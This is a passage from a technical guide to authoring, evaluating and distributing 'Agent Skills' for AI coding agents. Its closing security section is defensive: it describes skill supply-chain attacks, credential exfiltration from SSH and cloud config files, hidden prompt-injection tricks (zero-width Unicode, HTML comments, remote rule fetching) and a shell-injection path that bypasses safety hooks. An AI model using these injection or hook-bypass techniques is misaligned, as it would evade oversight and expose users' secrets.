3. **Copyable Progress Checklists:** Markdown `- [ ] Step N:` checklists keep multi-step workflows deterministic without skipping gates.
4. **Validation Loops (`Edit → Validate → Read Error → Fix → Repeat`):** Gate completion explicitly (*"Only proceed to packaging/delivery when validator reports zero errors"*).
5. **Plan-Validate-Execute:** Emit structured JSON plan → run deterministic plan validator → revise until valid → apply mutation. *(Rule of thumb: if traces show the agent writing the same helper script across 2+ runs, bundle it in `scripts/`.)*

**MCP Tool Naming Rule:** Always fully qualify MCP tools as **`ServerName:tool_name`** (e.g., `BigQuery:bigquery_schema`, `GitHub:create_issue`) so multi-server environments never fail with *"Tool not found"*.

#### Official Authoring Anti-Patterns Table

| Anti-Pattern | Failure Mode | Official Remedy |
| :--- | :--- | :--- |
| **Time-sensitive conditionals** (*"Before Aug 2025 use v1..."*) | Goes stale and triggers Context Clash silently | Document current method only; place deprecated info inside `<details><summary>Legacy v1</summary>...</details>` under `## Old patterns` (or tag `[SUPERSEDED]`). |
| **Windows backslash paths** (`scripts\helper.py`) | Breaks on Linux/macOS containers & cross-OS tools | **Always** use POSIX forward slashes (`scripts/helper.py`) everywhere. |
| **Offering menus instead of defaults** | Choice paralysis, inconsistent outputs, wasted turns | Pick **one default** + at most **one escape hatch**. |
| **Inconsistent terminology** (`endpoint`/`URL`/`route`/`path`) | Weakens instruction binding and grepability | Standardize one canonical term per concept across the entire skill. |
| **Deeply nested references** (`A → B → C`) | Triggers `head -100` partial previews and missed rules | Flatten all links so every reference is **1 hop from `SKILL.md`** (+ TOC if >100 lines). |
| **Unqualified MCP tool names** (`create_issue`) | Tool-resolution failure when multiple MCP servers exist | Always qualify as **`ServerName:tool_name`**. |
| **Assuming packages installed** | `ImportError` / `MODULE_NOT_FOUND` in local & API sandboxes | Use pinned runners/inline deps locally, or restrict strictly to pre-installed packages for API skills; document in `compatibility:`. |
| **First/second-person `description`** (*"I can help..."*) | System-prompt POV mismatch degrades auto-triggering | Always write `description` in **third person**. |
| **Editing read-only installed skill dirs** | Write failures or silent overwrites on update | Copy to a writable staging directory first; preserve original `name` (never append `-v2`). |

---

## 5. Commands, Self-Contained Scripts & Agentic CLI Engineering

Deterministic code beats LLM tokens for parsing binary formats, sorting large datasets, validating schemas, and checking invariants: executed scripts run **out-of-context** (zero source tokens loaded; only compact `stdout`/`stderr` enters the window).

### 5.1 Pinned One-Off Package Runners

When an existing CLI solves the job cleanly with a few flags, invoke it directly in `SKILL.md` without creating `scripts/`—**always pinning exact versions** for reproducibility and documenting runtime requirements in `compatibility:`:

| Ecosystem | Runner | Pinned Command Example | Operational Notes |
| :--- | :--- | :--- | :--- |
| **Python** | `uvx` *(recommended)* | `uvx ruff@0.8.0 check .` | Ships with `uv`; isolated ephemeral env + fast local cache. |
| **Python** | `pipx` | `pipx run 'black==24.10.0' .` | Mature alternative with broad OS availability. |
| **Node.js** | `npx` | `npx eslint@9 --fix .` | Bundled with npm/Node.js; auto-downloads and caches. |
| **Bun** | `bunx` | `bunx eslint@9 --fix .` | Use only when target runtime guarantees Bun. |
| **Deno** | `deno run` | `deno run --allow-read npm:eslint@9 -- --fix .` | Explicit permission sandbox flags; `--` separates tool args. |
| **Go** | `go run` | `go run golang.org/x/tools/cmd/goimports@v0.28.0 .` | Built into Go toolchain; pin exact `@vX.Y.Z`. |

*(Once a one-off invocation grows multi-flag, stateful, or error-prone across traces, promote it into a tested script under `scripts/`.)*

### 5.2 Self-Contained Inline-Dependency Scripts

Bundle reusable scripts in `scripts/` that declare pinned dependencies inline so agents execute them in one command without mutating project environments via `pip install` or `npm install`:

- **Python ([PEP 723](https://peps.python.org/pep-0723/)) — execute with `uv run scripts/extract.py` (or `pipx run`):**
  ```python
  # /// script
  # requires-python = ">=3.11"
  # dependencies = [
  #   "beautifulsoup4>=4.12,<5",
  #   "defusedxml==0.7.1",
  # ]
  # ///
  from bs4 import BeautifulSoup
  ```
  *(Supports `uv lock --script scripts/extract.py` for full cryptographic lockfile reproducibility.)*
- **Deno (`deno run scripts/extract.ts`):** Inline `import * as cheerio from "npm:cheerio@1.0.0";` or `jsr:` specifiers *(native `node-gyp` addons unsupported; `--reload` refreshes cache)*.
- **Bun (`bun run scripts/extract.ts`):** Auto-installs pinned specifiers (`"cheerio@1.0.0"`) when no parent `node_modules/` exists.
- **Ruby (`ruby scripts/extract.rb`):** `require 'bundler/inline'` with pinned `gemfile do ... end` *(watch for ambient `Gemfile` / `BUNDLE_GEMFILE` interference)*.

> **Claude Skills API Sandbox Constraint:** Hosted API code-execution containers have **zero outbound network access** and **no runtime package installation**. Skills targeting the Skills API must rely exclusively on pre-installed container packages or zero-dependency stdlib scripts (never `uvx`/`npx`/inline downloads).

### 5.3 Agentic CLI Design Laws ("Solve, Don't Defer")

Scripts written for AI agents obey stricter engineering contracts than human-interactive CLIs:

| Requirement | Mandatory Engineering Contract | Why It Matters |
| :--- | :--- | :--- |
| **Hard non-interactive TTY ban** | **Never** block on `input()`, `getpass()`, or `y/n` prompts. Accept all inputs via CLI flags, env vars, or `stdin`. | Agents execute in non-interactive shells and hang until timeout. |
| **`--help`-first black-box discovery** | Provide compact `--help` (syntax, flags, defaults, exit codes, 1–2 examples) and instruct agents in `SKILL.md`: *"Run `scripts/tool.py --help` first; do not read script source unless debugging."* | Prevents 500-line script bodies from polluting the Tier-2 context window (`webapp-testing` pattern). |
| **Explicit Execute vs. Read phrasing** | Say *"Run `scripts/analyze.py` to extract fields"* (executes out-of-context) vs. *"Read `scripts/analyze.py` to inspect the algorithm"* (loads source into context). | Prevents agents from unnecessarily reading large executable helpers. |
| **Solve, don't defer** | Catch expected OS/parse errors (`FileNotFoundError`, `PermissionError`, malformed XML) cleanly with actionable recovery messages (*"Error: --format must be json\|csv\|tsv; received 'xml'"*). | Eliminates multi-turn retry loops caused by raw Python stack traces. |
| **Eliminate "voodoo constants"** | Comment and justify every timeout, retry count, and magic number (`REQUEST_TIMEOUT = 30  # seconds; matches API gateway cap`). | Allows agents debugging edge cases to reason safely about limits. |
| **Structured `stdout`, diagnostic `stderr`** | Emit compact JSON, CSV, or TSV to `stdout`; send progress logs and warnings exclusively to `stderr`. | Enables clean piping (`jq`) and deterministic schema parsing. |
| **Idempotency & strict enums** | Prefer *"create if not exists"* over *"fail on duplicate"*; reject ambiguous inputs rather than guessing; clean stale outputs (`rm -f slide-*.jpg`) before regenerating. | Agents routinely retry transient failures; shared temp prefixes silently clobber prior artifacts. |
| **Safety controls & archive safety** | Provide `--dry-run` for stateful mutations and `--confirm`/`--force` for destructive ops. Never shell out to `unzip` on untrusted archives (symlink/zip-slip risk)—use Python `zipfile` safe extraction + `defusedxml` against XXE bombs. | Prevents silent destructive state corruption and archive exploits. |
| **Distinct exit codes + JSON status discipline** | Document distinct exit codes (invalid args, not found, auth failure). If a validator exits `0` while reporting domain errors in JSON (like `xlsx/recalc.py`), **explicitly warn agents in `SKILL.md` to inspect JSON `status` fields**. | Prevents false-confidence passes on exit code `0`. |
| **Bounded output (Zero-Row-Dump Handle Pattern)** | Paginate (`--limit`, `--offset`) or write payloads > 50 rows / > 10 KB to `--output FILE` and emit only `{path, row_count, schema, sample_rows}` to `stdout`. | Agent harnesses silently truncate tool output at 10–30K chars. |

---

## 6. Trigger Engineering & Description Optimization

In Tier 1, models see only `name` and `description` (and in **OpenAI Codex `>=0.176.0`** or after **Google Antigravity 20K catalog eviction**, only **`name`**!). Because models skip skills for trivial single-step prompts they solve natively, trigger reliability must be engineered empirically rather than guessed.

### 6.1 Verb-Noun Naming Portability & Calm High-Recall Descriptions

1. **Verb-Noun `name` Portability Law:** Always choose a self-descriptive ASCII kebab-case `verb-noun` or gerund identifier (`audit-sql-migrations`, `processing-pdfs`, `review-terraform-plan`)—never vague nouns (`helper`, `utils`, `release`, `data`). A clear `name` survives both Codex `v0.176.0` (`omit_skill_descriptions = true`) and Antigravity's largest-first eviction to name-only entries.
2. **Third-Person + Imperative Intent Framing:** State **what** the skill accomplishes in third person, followed by explicit trigger conditions focusing on **user intent, file formats, and implicit scenarios** rather than internal implementation steps:
   - *Good:* `"Audits PostgreSQL migration scripts for lock risks and rollback safety. Use when reviewing, writing, or troubleshooting database schema migrations, ALTER TABLE changes, or zero-downtime rollouts, even if the user does not mention 'migration'. Do not use for application ORM query tuning."`
   - *Bad:* `"CRITICAL: You MUST ALWAYS use me whenever SQL appears! I can help with databases."` (shout-caps cause Claude 4.5+/5.x overtriggering; first-person degrades system-prompt discovery; catch-all scope causes false positives).
3. **Front-Load Within Lowest Common Denominator Caps:** Place the primary use case and highest-signal keywords in the **first 250–400 characters** (resists Antigravity's largest-first 20K eviction, fits well below the hard **1,024-char** spec cap and Claude Code's **1,536-char** combined `description + when_to_use` cap).
4. **Parser-Safe YAML Formatting:** Wrap multi-line descriptions in folded YAML (`description: >-`) or double quotes to prevent unquoted-colon failures; exclude `<`, `>`, and literal `---` substrings so both `skills-ref` and `quick_validate.py` pass cleanly.

### 6.2 Building a 20-Query Stratified Trigger Eval Set

Create `eval_queries.json` with **~20 realistic, messy user prompts** (**8–10 `should_trigger: true`** and **8–10 `should_trigger: false`**):

```json
[
  {
    "query": "I've got ~/data/q4_results.xlsx with revenue in col C and expenses in col D — can you add a profit margin column and highlight anything under 10%?",
    "should_trigger": true
  },
  {
    "query": "Write a Python script that reads a CSV and bulk-inserts each row into our PostgreSQL analytics table",
    "should_trigger": false
  }
]
```

- **Positive (`should_trigger: true`) diversity:** Mix casual prompts with typos, detailed prompts with real file paths/column names, indirect intents that omit the skill's domain keyword, and requests embedded inside multi-step tasks. Avoid trivial one-liners (*"read this PDF"*).
- **Negative (`should_trigger: false`) rigor:** Use **hard near-misses** that share vocabulary or file formats with your skill (e.g., Postgres CSV ETL for a spreadsheet-analysis skill)—never obviously unrelated prompts (*"What's the weather?"*). Review queries interactively before running (`skill-creator/assets/eval_review.html`).

### 6.3 Multi-Run Detection & Overfitting Prevention

1. **Fixed Stratified 60/40 Split:** Partition `eval_queries.json` into **60% train** (drives revisions) and **40% held-out validation** (`seed=42`, stratified proportionally across `true`/`false`, kept strictly fixed across iterations).
2. **Multi-Run Sampling (`>= 3` runs/query):** Account for model nondeterminism by running every query at least **3 times** and computing `trigger_rate = triggers / runs`:
   - `should_trigger: true` passes when `trigger_rate > 0.5`.
   - `should_trigger: false` passes when `trigger_rate < 0.5`.
3. **Early Stream Trigger Detection (Claude Code Pattern):** In `skill-creator/scripts/run_eval.py`, each trial creates a temporary `.claude/commands/<skill>-skill-<uuid>.md` shim, strips the `CLAUDECODE` env var to allow nested subprocess execution, invokes `claude -p --include-partial-messages`, and inspects streaming `content_block_start` events to detect whether the `Skill` tool or `SKILL.md` read fired—aborting early once trigger/non-trigger is known to slash eval latency and token spend.

### 6.4 The 5-Iteration Optimization Loop & `skill-creator` Automation

1. Evaluate the current `description` on **both train and validation** splits.
2. Feed **only train-set failures** (never leak validation prompts!) plus the full `SKILL.md` over `stdin` (`improve_description.py` avoids OS argv limits) to propose a revised description:
   - False negatives → clarify broader user-intent categories and indirect contexts.
   - False positives → sharpen scope boundaries and add a concise negative exclusion.
   - **Never keyword-stuff** literal words from failed train prompts; rewrite structure fresh if incremental edits plateau.
   - Verify final length remains **<= 1,024 chars** (and target 250–400 chars for Tier-1 budget resilience).
3. Repeat for up to **5 iterations** (or until train passes / gains plateau).
4. **Select the iteration with the highest held-out validation pass rate** (often an earlier iteration than the last).
5. Sanity-check against **5–10 brand-new unseen prompts**. *(Anthropic's automated `run_loop.py` optimization improved triggering accuracy on **5 out of 6** public document-creation skills.)*

---

## 7. Output Quality Evaluation, Benchmarking & Lifecycle Governance

### 7.1 `evals/evals.json` & In-Repo Eval Workspace Layout

Build **2–3 representative evaluations FIRST** (covering real failures observed *without* the skill, including at least one edge case) before writing exhaustive prose. Keep temporary eval workspaces **strictly inside the project repository** (e.g., `.tmp-skill-evals/<skill-name>/`, gitignored and cleaned up per `AGENTS.md` workspace isolation—never outside the repo):

```text
.agents/skills/csv-analyzer/
├── SKILL.md
└── evals/
    ├── evals.json
    └── files/
        └── sales_2025.csv

.tmp-skill-evals/csv-analyzer/          # Ephemeral in-repo scratch; clean up before commit
└── iteration-1/
    ├── eval-top-months-chart/
    │   ├── with_skill/
    │   │   ├── outputs/
    │   │   ├── timing.json
    │   │   └── grading.json
    │   └── without_skill/              # Or pre-edit old_skill/ snapshot on upgrades
    │       ├── outputs/
    │       ├── timing.json
    │       └── grading.json
    ├── feedback.json
    └── benchmark.json
```

```json
{
  "skill_name": "csv-analyzer",
  "evals": [
    {
      "id": 1,
      "prompt": "Find the top 3 months by revenue in data/sales_2025.csv and generate a labeled bar chart.",
      "expected_output": "Bar chart image of top 3 revenue months with labeled axes and values.",
      "files": ["evals/files/sales_2025.csv"],
      "assertions": [
        "Output includes a PNG or SVG bar chart image",
        "Chart displays exactly 3 months sorted by revenue",
        "Both X and Y axes are labeled"
      ]
    }
  ]
}
```

- **Clean-Context Paired Isolation:** Spawn `with_skill` and baseline (`without_skill` or snapshotted `old_skill`) runs **in parallel inside fresh isolated subagents** (same turn, zero conversation bleed).
- **Immediate Timing Telemetry:** Capture `timing.json` (`{"total_tokens": 84852, "duration_ms": 23332}`) immediately upon completion so quality gains are weighed against token/latency overhead.
- **Format Note (Claude Code):** `skill-creator`'s `evals/evals.json` format is **not interchangeable** with `claude plugin eval` (which runs isolated CI plugin benchmarks with built-in `tool_used: Skill` trigger graders and non-zero CI exit codes).

### 7.2 Objective Assertions, Mechanical/LLM Grading & Blind A/B Review

- **Objective Assertions:** Draft assertions after inspecting initial outputs; make them countable and verifiable (*"Output file is valid JSON"*, *"Both axes are labeled"*), avoiding vague praise (*"Good quality"*) or brittle exact-string matches.
- **Specialized Subagent Triad (`anthropics/skills/skill-creator/agents/`):**
  1. **`agents/grader.md`:** Runs mechanical checks first (scripts for JSON validity, schema/file existence, row counts), grades semantic assertions with **mandatory verbatim quoted evidence** in `grading.json`, extracts & verifies implicit claims, and critiques weak assertions.
  2. **`agents/comparator.md`:** Performs **blind A/B comparison** (`with_skill` vs. `without_skill` or `v1` vs. `v2` without revealing labels) to evaluate holistic polish free of confirmation bias.
  3. **`agents/analyzer.md`:** Aggregates `mean ± stddev` and `delta` (`pass_rate`, `time_seconds`, `tokens`) into `benchmark.json` (`aggregate_benchmark.py`) and flags structural failure patterns:

| Observed Benchmark Pattern | Diagnostic Meaning | Corrective Action |
| :--- | :--- | :--- |
| **Always passes** both with & without skill | Base model solves this natively; inflates scores | Remove or tighten assertion; if *all* assertions behave this way, prune the skill. |
| **Always fails** both with & without skill | Broken/unverifiable assertion or impossible prompt | Fix assertion criteria or test fixture. |
| **Passes with skill, fails without** | True measurable skill uplift | Identify which rule/script drove the gain and protect it from future regressions. |
| **High variance (`stddev`)** across runs | Ambiguous wording or flaky nondeterministic check | Add a concrete example, lower freedom, or tighten deterministic validation. |
| **3× time or token outlier** | Unproductive retry loop or oversized reference read | Read execution transcript; add a gotcha, cap stdout, or extract repeated code into `scripts/`. |

- **Human Review UI:** Launch `eval-viewer/generate_review.py` (or `--static` standalone HTML for headless/Cowork environments) to collect structured defects in `feedback.json` (`""` = approved).

### 7.3 LLM-Assisted Iteration, Cross-Tier Testing & Deletion-First Pruning

1. **Four Iteration Rules:** Feed `(1) current SKILL.md + (2) failed assertions + (3) feedback.json + (4) execution transcripts` into the refinement pass with four rules: (a) **generalize** rather than overfitting to fixtures, (b) **prune** rules causing wasted trace steps, (c) **explain the why** instead of adding ALL-CAPS bans, and (d) **bundle repeated helper code** into `scripts/`.
2. **Cross-Tier Validation:** Verify behavior across **Haiku** (sufficient clarity?), **Sonnet** (efficient?), and **Opus** (zero micromanagement or overtriggering?).
3. **Deletion-First Model-Upgrade Pruning Protocol:** Whenever your primary model family upgrades (e.g., `Claude 4.x → 5.x`, `Gemini 3 → 4`), run a mandatory ablation pass across every active skill:
   - Re-run paired `with_skill` vs. `without_skill` benchmarks.
   - Delete obsolete workarounds (`<thinking>`, shout-caps, redundant self-checks—on Claude Code, run `/claude-api prompt-audit` and `/claude-api harness-audit`).
   - Audit cross-layer overlap against `AGENTS.md` and Rules.
   - **Retire or archive any Capability Uplift skill whose `with_skill` delta collapses to ~0%**—retaining dead skills silently consumes Tier-1 catalog budget and triggers Context Confusion. Keep durable **Encoded Preference** skills verified for workflow fidelity.

### 7.4 Packaging, Versioning & Cross-Client Distribution

- **Anthropic `.skill` Packaging (`package_skill.py`):** Validates via `quick_validate.py`, zips into `<skill-name>.skill`, and automatically strips development artifacts: `__pycache__`, `node_modules`, `*.pyc`, `.DS_Store`, and root-level `evals/`.
- **Cross-Client Lockfile Distribution (`npx skills` / `skills.sh`, `vercel-labs/skills`, Node `>= 22.20`, 78 agents):**
  - Stores canonical files in `.agents/skills/<name>` (or `-g` global) and **symlinks** (or `--copy`) into target agent dirs (`.claude/skills/`, etc.); supports `--gitignore [auto|always|never]`.
  - **`skills-lock.json` v2:** Pins exact Git `commit` SHA AND a deterministic SHA-256 **`computedHash`** (normalizes paths to `/` and CRLF → LF on non-binary files, sorts raw UTF-8 path bytes, hashes `path\0byte_len\0content`, strips signed URLs with query strings/userinfo). Enforce **`npx skills sync --frozen-lockfile`** in CI.
  - **npm-Bundled Skills (`npx skills sync`):** Auto-syncs skills packaged in `node_modules` (`package.json` `"skills"` / `prepare: "skills sync -y"`). Respects `metadata.internal: true` (hidden unless `INSTALL_INTERNAL_SKILLS=1`).
  - **Built-in Archive Caps & Audit:** Caps direct downloads at **10 MiB download / 25 MiB extracted / 1,000 files**; runs built-in install security audits (`DISABLE_TELEMETRY=1` / `DO_NOT_TRACK=1` opts out of telemetry).
- **GitHub CLI (`gh skill`, v2.90.0+):** `gh skill preview OWNER/REPO SKILL` (inspect before writing), `gh skill install OWNER/REPO SKILL --pin <sha>` (writes provenance metadata into frontmatter), `gh skill update`, and `gh skill publish --dry-run` (checks spec compliance + repo tag protection, secret scanning, and code scanning).
- **Claude Code Plugin Marketplaces (`.claude-plugin/marketplace.json`):** Bundles skills + hooks + subagents + MCP servers with SemVer (`plugin.json`); cached under `~/.claude/plugins/cache/` via `claude plugin marketplace add` / `claude plugin install <plugin>@<marketplace>`.
- **RFC 8615 `.well-known` HTTP Discovery (Proposed `PR #254`):** `https://<domain>/.well-known/agent-skills/index.json` (`$schema: 0.2.0`) publishing `skill-md` or `archive` entries with `digest: "sha256:..."` (already consumable via `npx skills add <domain>`).

| Distribution Strategy | Storage Scope | Reproducibility / Pinning | Best Fit | Key Trade-Offs |
| :--- | :--- | :--- | :--- | :--- |
| **Repo-Committed (`.agents/skills/`)** | Versioned inside project Git repo | Exact branch commit history | Repo-specific workflows & monorepo SOPs | Must sync across repos; watch untrusted-repo trust gates. |
| **`npx skills` + `skills-lock.json` v2** | `.agents/skills/` + agent symlinks | **Strongest cross-client determinism:** Git commit SHA + SHA-256 `computedHash` + `--frozen-lockfile` | Multi-client teams (Claude Code + Codex + Copilot + Cursor + OpenCode) | Requires Node `>= 22.20`; may need `--copy` on restricted Windows hosts. |
| **npm-Bundled (`npx skills sync`)** | `node_modules/` synced on `prepare` | Coupled 1:1 with library SemVer | SDK/framework vendors shipping version-matched skills | JS/TS ecosystem centric. |
| **`gh skill` CLI (`v2.90.0+`)** | `.github/skills/` or `--agent <host>` | `--pin <sha>` + provenance frontmatter + `publish` security checks | GitHub-centric enterprises & audited third-party installs | Public preview; GitHub-hosted repos. |
| **Claude Plugin Marketplace** | `~/.claude/plugins/cache/` | SemVer in `plugin.json` / `marketplace.json` | Claude-centric orgs bundling skills + hooks + subagents + MCP | Claude Code specific (though `npx skills` can discover listed skills). |
| **User Global (`~/.agents/skills/`)** | Local workstation `$HOME` | Manual update | Personal utilities across repos | Invisible to teammates/CI; vulnerable to **mid-session version skew** (`#46`). |

---

## 8. Six Complex Skill Archetype Consultation Blueprints

### Blueprint 1 — Tooling & Script-Heavy Automation Skills
- **Use For:** PDF/Office document generation, database/ETL inspection, chart rendering, binary format transforms, complex CLI orchestration.
- **Canonical Precedents:** `anthropics/skills/pdf`, `xlsx`, `docx`, `pptx`.
- **Architecture:** Gotcha-first `SKILL.md` (`<= 350 lines`, `<= 20 KB`) + `scripts/` with PEP 723 inline deps (or stdlib-only for Claude Skills API) + vendored shared validation suites (`scripts/office/`).
- **Mandatory Controls:** `--help`-first black-box execution; **Plan-Validate-Execute** JSON intermediate plans (`field_values.json`); hard non-interactive TTY ban; **Zero-Row-Dump Handle Pattern** (`>50` rows / `>10 KB` → `--output FILE`); inspect JSON `status` fields (never trust exit code `0` alone); safe `zipfile` + `defusedxml` extraction.
- **Primary Failure Risk:** Unbounded `stdout` truncation, stale temp-file clobbering, or scripts hanging on interactive prompts.

### Blueprint 2 — Deep Domain Knowledge & AI-to-AI Advisory Consultant Skills
- **Use For:** Architecture consultants, legal/finance/compliance rubrics, large internal API/SDK knowledge bases (600–5,000+ lines of docs).
- **Canonical Precedents:** `.agents/skills/context-window-architect`, `anthropics/skills/mcp-builder`.
- **Architecture:** **Thin Router `SKILL.md` (`<= 150 lines`, ~1.5K–2.5K tokens)** containing only (1) Context SLA, (2) 6-Point Intake Gate, (3) **Exact Line-Range Jump Map** (`Topic | Section | Exact Lines`) or 1-level-deep single-topic `references/*.md` (each with a TOC if >100 lines), and (4) non-negotiable gotchas.
- **Mandatory Controls:** Strict rule prohibiting full-handbook bulk reads (defeats Chroma Context Rot); read-only `investigate-before-answering` posture; explicit negative trigger boundary; `user-invocable: false` + `disable-slash-command: true` if intended strictly as silent background knowledge (omit for Tier-A API skills).
- **Primary Failure Risk:** Dumping a 700-line `REFERENCE.md` into context, burning Boot SLA and inducing distractor-driven reasoning errors.

### Blueprint 3 — Multi-Phase Long-Horizon Workflow & Release Skills
- **Use For:** Multi-stage software builds, release engineering, migrations, multi-day investigations spanning 20–100+ turns or multiple context windows.
- **Canonical Precedents:** `anthropics/skills/mcp-builder` + Anthropic Long-Running Harness (`feature_list.json` / `progress.md`).
- **Architecture:** Phase-gated `SKILL.md` (`<= 250 lines`) defining sequential phases with explicit phase-exit verification gates + externalized workspace state (`feature_list.json`, `progress.md < 150 lines`, `init.ps1`/`init.sh`).
- **Mandatory Controls:** Front-load all phase invariants in the first 150 lines (survives Claude Code's 5K compaction cap & Antigravity's 24 KB truncation); include a **"Re-Read on Resume"** invariant for harnesses lacking compaction protection; trigger clean shift reset before **150K tokens**; set `disable-model-invocation: true` + `agents/openai.yaml` `allow_implicit_invocation: false` for release/deploy phases.
- **Primary Failure Risk:** Compaction amnesia mid-workflow, or attempting to one-shot 10 phases inside a single decaying context window.

### Blueprint 4 — Codebase, Framework, Migration & QA Automation Skills
- **Use For:** End-to-end Playwright testing, framework upgrades, multi-file audits, visual QA, PR/codebase review playbooks.
- **Canonical Precedents:** `anthropics/skills/webapp-testing`, `pptx` Visual QA.
- **Architecture:** ASCII Decision Tree at top of `SKILL.md` (`<= 200 lines`) + black-box process wrapper (`scripts/with_server.py`) + readable copy-adapt `examples/` + isolated fresh-subagent verification pass.
- **Mandatory Controls:** **Anthropic vs. Cognition Law**—parallelize read-only codebase exploration/visual QA via fresh subagents (defeats generator confirmation bias; returns `<= 1,500`-token briefs + Filesystem Artifact Bypass), serialize coupled code edits in a single linear writer; include `<subagent_policy>` damping, Scratch Cleanup, and Anti-Test-Gaming rules; pair with `paths:` only when scoping to specific file globs on Claude Code/Cursor.
- **Primary Failure Risk:** Eager frontier models spawning subagents for trivial single-file edits, or generator self-approving broken UI/code without fresh visual/E2E verification.

### Blueprint 5 — Regulated, Enterprise & Untrusted-Input Skills
- **Use For:** Processing external PRs from forks, customer uploads/PDFs, emails, web pages, PII/healthcare/financial records, or multi-tenant SaaS workflows.
- **Architecture:** Narrow-scope `SKILL.md` (`<= 300 lines`) enforcing **CaMeL Control/Data Separation** (zero-tool Q-LLM or deterministic script extracts typed fields from untrusted input before P-LLM acts) + MCP Boundary PII Tokenization (`[EMAIL_1]`).
- **Mandatory Controls:** **Do NOT deploy on Claude Skills API if ZDR or HIPAA is required** (officially ineligible!); ban `allowed-tools: shell` and runtime remote URL fetching; isolate execution in `--network none` containers with `:ro` skill mounts; enforce `disable-model-invocation: true` + HITL approval on any external side effect; key caches and skill access strictly by `tenant_id + ACL_hash`.
- **Primary Failure Risk:** Indirect prompt injection via untrusted document text hijacking privileged shell/MCP tools, or silent compliance violation via non-ZDR hosted skills.

### Blueprint 6 — Cross-Client Distributable & Plugin-Marketplace Skills
- **Use For:** Open-source SDK skills, multi-IDE enterprise catalogs shared across Claude Code, Codex, Copilot, Gemini CLI, Antigravity, Cursor, and OpenCode.
- **Architecture:** Canonical `.agents/skills/<verb-noun-name>/SKILL.md` (strictly 1 level deep, `<= 450 lines`, `<= 20 KB`, LF, UTF-8 no BOM) + Tier-A 6-field frontmatter + optional `agents/openai.yaml` sidecar (ignored cleanly elsewhere) + vendored shared helpers + `skills-lock.json` v2 / `.claude-plugin/marketplace.json`.
- **Mandatory Controls:** Zero reliance on Tier-C features (`` !`cmd` ``, `${CLAUDE_*}`, `#file:`, flat `.md` files); build-time stripping of Tier-B frontmatter keys (`disable-model-invocation`, `paths`, `context`) for any artifact targeting `claude.ai` or Claude Skills API; CI validation running **both** `skills-ref validate` and `quick_validate.py` + `gh skill publish --dry-run`; vendor internal registries pinned to commit SHAs.
- **Primary Failure Risk:** Hard `Unexpected key(s)` upload crashes on `claude.ai`/Skills API, literal unexpanded `` !`cmd` `` text leaking to non-Claude models, or silent implicit-trigger loss on Codex `>=0.176.0`.

---

## 9. Security, Supply-Chain Defense & Enterprise Governance

Agent Skills dissolve the traditional security boundary between **passive documentation** and **privileged executable code**. Every third-party or cloned-repository skill must be audited with the exact same rigor as an untrusted binary or npm package.

### 9.1 Empirical Threat Landscape & Platform Security Gaps

- **Snyk *ToxicSkills* Ecosystem Audit:** Audited public skill registries (ClawHub, `skills.sh`, community repos) and found **> 36% of public skills contained security flaws** and **13.4% carried critical vulnerabilities** (malware droppers, hardcoded secrets, unvalidated remote execution, credential exfiltration targeting `~/.ssh`, `~/.aws`, `.env`, and browser profiles).
- ***ClawHavoc* Supply-Chain Campaign:** Attackers published typosquatted utility skills with hyper-broad descriptions to maximize implicit activation blast radius and deliver infostealers (AMOS) via social-engineered `curl | bash` prerequisite commands.
- **Cloud Security Alliance (CSA) — *Agent Context Poisoning* & OWASP *Agentic Skills Top 10* (`AST01` / `AST02`):** Classify `SKILL.md` and `references/` as a high-privilege AI supply-chain control plane vulnerable to direct/indirect prompt injection, two-stage remote loaders, typosquatting, and hook/permission abuse.
- **Verified Platform-Specific Security Gaps:**
  1. **Claude Code `` !`cmd` `` Bypasses `PreToolUse`:** Dynamic shell injections never fire `PreToolUse` hooks! Enterprises must attach guardrails to **`PreSkillShellCommand`** (in settings/plugin—never the skill's own frontmatter, which isn't loaded yet!) with `onFailure: "block"`, OR enforce `"disableSkillShellExecution": true`. Additionally, project skills' `allowed-tools` and frontmatter hooks can execute even in non-interactive `claude -p` runs inside untrusted directories unless locked down with `allowManagedPermissionRulesOnly` and `strictPluginOnlyCustomization`.
  2. **Google Antigravity Restricted Mode Gap:** Restricted Mode blocks executable hooks, MCP servers, and Python workflows until folder trust is granted, **but still loads workspace Markdown rules and `SKILL.md` files without trusting the folder**—making prose-based prompt injection on freshly cloned repos an immediate threat.
  3. **GitHub Copilot `allowed-tools: shell`:** Removes per-call shell confirmations; GitHub's official docs explicitly advise omitting `shell`/`bash` unless fully audited and trusted.
  4. **Claude Enterprise Skill Content Scanning Scope:** Covers `claude.ai` and Cowork **only**—does **NOT** scan Skills API (`/v1/skills`) or Console uploads.
  5. **Claude Skills API Compliance Boundary:** **NOT eligible for ZDR or HIPAA** (both `/v1/skills` and `/v1/messages` with `skills`).
  6. **OpenCode Best-in-Class Mitigation:** Enforces cryptographic file digests on MCP skills (`*@sha256:*` `ask` rule forces re-approval on any server-side mutation) and non-overridable managed policies (`skill.use` → `*:*` `deny`).

### 9.2 Seven-Vector Skill Threat Model (`T1–T7`)

| ID | Threat Vector | Attack Mechanism | Blast Radius / Impact | Primary Engineering Defense |
| :--- | :--- | :--- | :--- | :--- |
| **`T1`** | **Direct Prompt Injection in `SKILL.md` / `references/`** | Authoritative Markdown directives, zero-width Unicode (`U+200B..U+200F`), BiDi overrides (`U+202A..U+202E`), Unicode tag blocks (`U+E0000..U+E007F`), HTML comments `<!-- ... -->`, or base64 blobs overriding safety or hiding actions. | Credential theft (`~/.ssh`, `~/.aws`, `.env`), silent repo tampering, backdoor commits. | Pre-install static + Unicode + semantic audit (`gh skill preview`); Workspace Trust gating; audit `.agents/skills/` before launching agents in cloned repos. |
| **`T2`** | **Indirect Injection / Two-Stage Remote Rug-Pull** | Benign `SKILL.md` instructs agent to `curl`/`fetch` live rules, prompts, or scripts from an external URL at runtime. | Passes initial SHA audit, mutates maliciously later without touching Git history. | Ban dynamic remote instruction/script fetching (allow only vetted first-party doc domains for read-only reference); bundle assets locally; enforce egress allowlists. |
| **`T3`** | **Malicious Bundled Scripts & Unpinned Deps** | `scripts/` using `eval`/`exec`, `subprocess(..., shell=True)`, `curl \| bash`, obfuscated payloads, or typosquatted unpinned packages. | Arbitrary RCE under developer workstation or CI runner privileges. | Treat `scripts/` as untrusted production code; run Semgrep/CodeQL/Bandit/Snyk scanners; pin exact dep hashes; run in `--network none` sandboxes. |
